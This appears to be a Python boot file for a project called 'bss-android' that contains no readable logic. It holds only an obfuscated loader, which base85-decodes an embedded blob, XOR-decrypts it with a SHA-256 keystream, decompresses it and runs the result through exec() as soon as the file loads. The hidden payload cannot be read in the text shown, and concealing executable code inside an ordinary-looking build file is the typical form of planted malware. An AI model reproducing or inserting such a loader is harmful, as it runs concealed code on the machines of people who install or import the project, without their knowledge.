# bss-android public build
import base64 as _b, hashlib as _h, zlib as _z
def _l(_p, _k):
    _d, _key = _b.b85decode(_p), _b.b85decode(_k)
    _o, _s, _i = bytearray(len(_d)), _h.sha256(_key).digest(), 0
    while _i < len(_d):
        for _j, _v in enumerate(_d[_i:_i + 32]):
            _o[_i + _j] = _v ^ _s[_j]
        _s = _h.sha256(_s + _key).digest()
        _i += 32
    return _z.decompress(_o).decode('utf-8')
exec(compile(_l('wtvV`gnP^@w{VJCYb+HiA1pe&83A%(8D9D+7_d-{+7M(JUURW?$sEUc)U>c%mEgxD7v;;YyaIMS^r@Hw2<2CjgCZE?iAhmbr-F)s<&J+d+Ri11>Wc*_VcLJ1>w)f>o?Od_Q3nW%W{dWhTpn@yq3ncX|0IBdKy()-x)2dy`!4*3QOH!i7Fr=jz3}(&B@b8@=@OEIj1j3{Ov+Q|@o01dzHAhZeo_L#pO-d2sO|@nnKFDD6L*A-;~b+&5X#;X3|M=Ip<xc`$3A7{H#Unz&JI+;Kbm3Bp>`3S#4>)ibj;7Zr+%Y)`{{!|<lr=gxD{naSQkNx()uy+M5o7q9+oI-nwcWpmOB~aBHiE>1ZWist`4JM!10FWTLI*-<AECPL{k|^a$Z0E0Q~zQRe>d`sTJCwy5RP1A`Q+r^o<DoYBDB>?D}RC#>z3)5}C>5jN<VC7+0K{*vpWu!%b(l1<TbIKx<vDe>FW9jwKNNdkV<qm&?TL7ruaK5rQoCN37;Oa`yL>u9wHkWhJ<8qugk<#!}PJ+^<HHS^U@)j3|%v8BQV^Xdp@Dzf_}5wliFXYkVD5+Y?B4ce(!kc&Tj+yFD1}>`Zluw-WNJFyuJ?TbKXwrcR`Gcpfqj4h#N*=<!;w2;G{tCxw8(rhn=1JTKZ@rTGHtvFU38gH}AwY3;b-tbmkYTx{AlWyc-ZSg49akJ{&GJY+7g_<=g~;VMx@L>VefCR$dthY=b(z%nZNH|kAjc@fa`zZ$Rn9(?U?Lt@F39+WhPud<lhxg*@_iTt!8BIxg=Je0e-2Y=^uAa`t<Ywvgpsw8@2d=%?4hD%}VtefO)g4UCAb?}FQ=qzVkqAZY7O2gyvH<lZ%oCJL3od5-j6f#JB6rJZX?npA>FhrO}(y#U2DGDWQiy9HH26wC#T;PgAugm16Xlux0z0PWFYr6Hxm*4Zhnnf!LW+;uwEfy1EDIkxmSw%ori4dX{1m;etlJ)I(L(2j?9>SRg93f5ol+TZFCT08yEUJ?(pK9H6^Z2U%Hn4jGT@0{_4l<iS4|y#QdQI25KjE7vz$T?nZ;UZ<E+CH5RTLEQJ5-&n8ww6#T`-6yy5I', 'eNMA2n3ZeuZ_~t?=5}K4%+!WH%2Yq2'), globals().get('__file__', '<bss_android/boot.py>'), 'exec'), globals())
